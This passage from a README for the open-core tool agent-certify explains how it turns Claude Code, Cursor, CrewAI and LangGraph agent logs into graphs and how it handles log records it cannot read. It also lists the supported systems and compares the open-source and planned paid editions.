is a guess: parallel branches interleave, so a trace without triggers can show a
transition the graph definition does not have. Traces from `astream_events` or
`stream_mode="debug"` carry triggers and do not rely on it.

## How Claude Code sessions map to graphs

| Log content | Graph |
|---|---|
| the main transcript's assistant | `claude` (orchestrator) |
| prompts typed by the person | `human` → `claude` |
| `tool_use` blocks | caller → `tool:<name>` (shared across agents) |
| `Agent` / `Task` calls (or any call with `subagent_type`) | caller → `agent:<id>` |
| `<session>/subagents/agent-<id>.jsonl` | that agent's own tool calls |
| `tool_result` with `is_error: true` | error count on the edge and the tool |

Streamed messages repeat `tool_use` blocks, so calls are de-duplicated by id.
Claude Code transcripts and MCP logs are read line by line; a Cursor
`.agent-trace` file of up to 50 MB is read whole (it may be a single JSON
document), larger ones line by line. Lines that cannot be read — malformed,
nested too deeply, or longer than 10 MB — are skipped and counted: the count
appears in the scan report, in JSON (`skipped_records`), in OTel spans and in
certificates. A warning is printed as soon as one record is skipped — on a
verification tool, an incomplete graph is worth saying out loud however small
the fraction — and the scan report gives that fraction. A directory scan reads
at most 1,000 session files and walks at most 5 folder levels.

A session without sub-agents is a star (one orchestrator, many tools) and has
FI = 1 by construction. Structure becomes informative once sub-agents share
tools: each shared tool closes a triangle with the orchestrator.

## Supported systems

- [x] Claude Code (JSONL logs from ~/.claude/)
- [x] Claude Code MCP server logs (`--include-mcp`)
- [x] Cursor Agent Trace (code provenance; `.agent-trace/`)
- [x] CrewAI (execution logs and event bus; `.json` / `.jsonl`)
- [x] LangGraph (event stream, debug stream or plain transition records)
- [ ] AutoGen (planned)
- [ ] OTel traces (planned)

New sources subclass `agent_certify.parser.BaseParser` and return an `AgentGraph`.

## Editions

agent-certify is open core. Everything on this page is the open-source command
line tool, under Apache 2.0, and stays that way: nothing in it will move to a
paid edition. The paid editions add what a team needs to run it across many
agent systems.

| | Open source | Enterprise *(planned)* | Cloud *(later)* |
|---|---|---|---|
| Parsers, topology, blast radius | ✓ | ✓ | ✓ |
| Baselines, anomaly detection, policy | ✓ | ✓ | ✓ |
| Signed certificates (your own key) | ✓ | ✓ | ✓ |
| MCP server, OpenTelemetry export, live watch | ✓ | ✓ | ✓ |
| Fleet view across all your agent systems | | ✓ | ✓ |
| Dashboard | | ✓ (on your infrastructure) | ✓ (hosted) |
| Alerts by e-mail, Slack or webhook | | ✓ | ✓ |
| Advanced policies | | ✓ | ✓ |
| Exportable audit reports for compliance | | ✓ | ✓ |
| Single sign-on (SSO) | | ✓ | ✓ |
| Support with a service-level agreement | | ✓ | ✓ |

**Enterprise** runs on your own infrastructure: your agent logs never leave it.
**Cloud** is the same service hosted by us, and will follow when there is demand
for it.

Interested in Enterprise, or in an early pilot? Get in touch through
[cognitive-engineering.dev](https://cognitive-engineering.dev).

## Links

- [sal-torch](https://pypi.org/project/sal-torch/) — structural analysis of AI models
- [sal-certify](https://cognitive-engineering.dev/sal-certify) — structural AI certification
- [cognitive-engineering.dev](https://cognitive-engineering.dev)

---

**agent-certify** is built by [Cognitive Engineering](https://cognitive-engineering.dev) (Switzerland).
License: [Apache 2.0](LICENSE).

[![sal-torch](https://img.shields.io/pypi/v/sal-torch?label=sal-torch)](https://pypi.org/project/sal-torch/)
[![sal-certify](https://img.shields.io/badge/sal--certify-cognitive--engineering.dev-ffbf00)](https://cognitive-engineering.dev/sal-certify)
